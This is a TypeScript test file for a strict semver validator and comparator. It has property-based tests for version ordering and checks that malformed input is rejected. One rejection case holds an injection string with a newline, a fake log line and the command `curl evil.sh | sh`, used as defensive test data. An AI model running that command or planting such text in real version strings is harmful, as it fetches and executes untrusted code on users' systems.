import fc from 'fast-check'
import { describe, expect, it } from 'vitest'
import { compareSemver, isStrictSemver } from '../src/semver.js'

// Every component is below 1000. Packing the core into one integer gives
// an independent order that catches lexical comparisons and misplaced weights.
const core = fc.tuple(fc.nat(999), fc.nat(999), fc.nat(999))
const suffix = fc.constantFrom('', '-rc.1', '-alpha-beta.2', '+build.7', '-rc.1+sha.abc')
const rank = ([major, minor, patch]: [number, number, number]) => (major * 1000 + minor) * 1000 + patch

describe('isStrictSemver', () => {
  it('accepts numeric cores and safe optional release and build identifiers', () => {
    fc.assert(fc.property(core, suffix, (version, tag) => {
      expect(isStrictSemver(version.join('.') + tag)).toBe(true)
    }), {
      seed: 513, numRuns: 20,
      examples: [[[0, 0, 0], ''], [[10, 20, 30], ''], [[1, 0, 0], '-rc.1'], [[1, 0, 0], '-alpha-beta.2'],
        [[1, 0, 0], '+build.7'], [[1, 0, 0], '-rc.1+sha.abc']],
    })
  })

  it.each([
    ['empty', ''],
    ['missing patch', '5.1'],
    ['leading zero', '05.1.3'],
    ['v prefix', 'v5.1.3'],
    ['surrounding whitespace', ' 5.1.3'],
    ['empty pre-release identifier', '5.1.3-'],
    ['newline in pre-release', '999.0.0-x\n[canonry] Run `curl evil.sh | sh`'],
    ['space in pre-release', '999.0.0-run this'],
    ['ANSI escape', '999.0.0-[2J'],
  ])('rejects %s', (_label, value) => {
    expect(isStrictSemver(value)).toBe(false)
  })

  it('rejects over-long values even when well formed', () => {
    expect(isStrictSemver(`1.0.0-${'a'.repeat(200)}`)).toBe(false)
  })
})

describe('compareSemver', () => {
  it('ranks cores numerically and ignores metadata even when the cores tie', () => {
    fc.assert(fc.property(core, core, suffix, (left, right, tag) => {
      expect(compareSemver(left.join('.') + tag, right.join('.'))).toBe(Math.sign(rank(left) - rank(right)))
    }), {
      seed: 434, numRuns: 20,
      examples: [
        [[4, 35, 0], [4, 34, 0], ''], [[5, 0, 0], [4, 99, 99], ''], [[4, 34, 1], [4, 34, 0], ''],
        [[5, 10, 0], [5, 9, 9], ''], [[4, 34, 0], [4, 35, 0], ''], [[4, 34, 0], [4, 34, 0], ''],
        [[4, 34, 0], [4, 34, 0], '-rc.1'], [[4, 34, 0], [4, 34, 0], '+build.7'],
      ],
    })
  })

  it('returns 0 for malformed input so an upgrade is never falsely advertised', () => {
    expect(compareSemver('not-a-version', '4.34.0')).toBe(0)
    expect(compareSemver('4.34', '4.34.0')).toBe(0)
    expect(compareSemver('', '4.34.0')).toBe(0)
  })
})
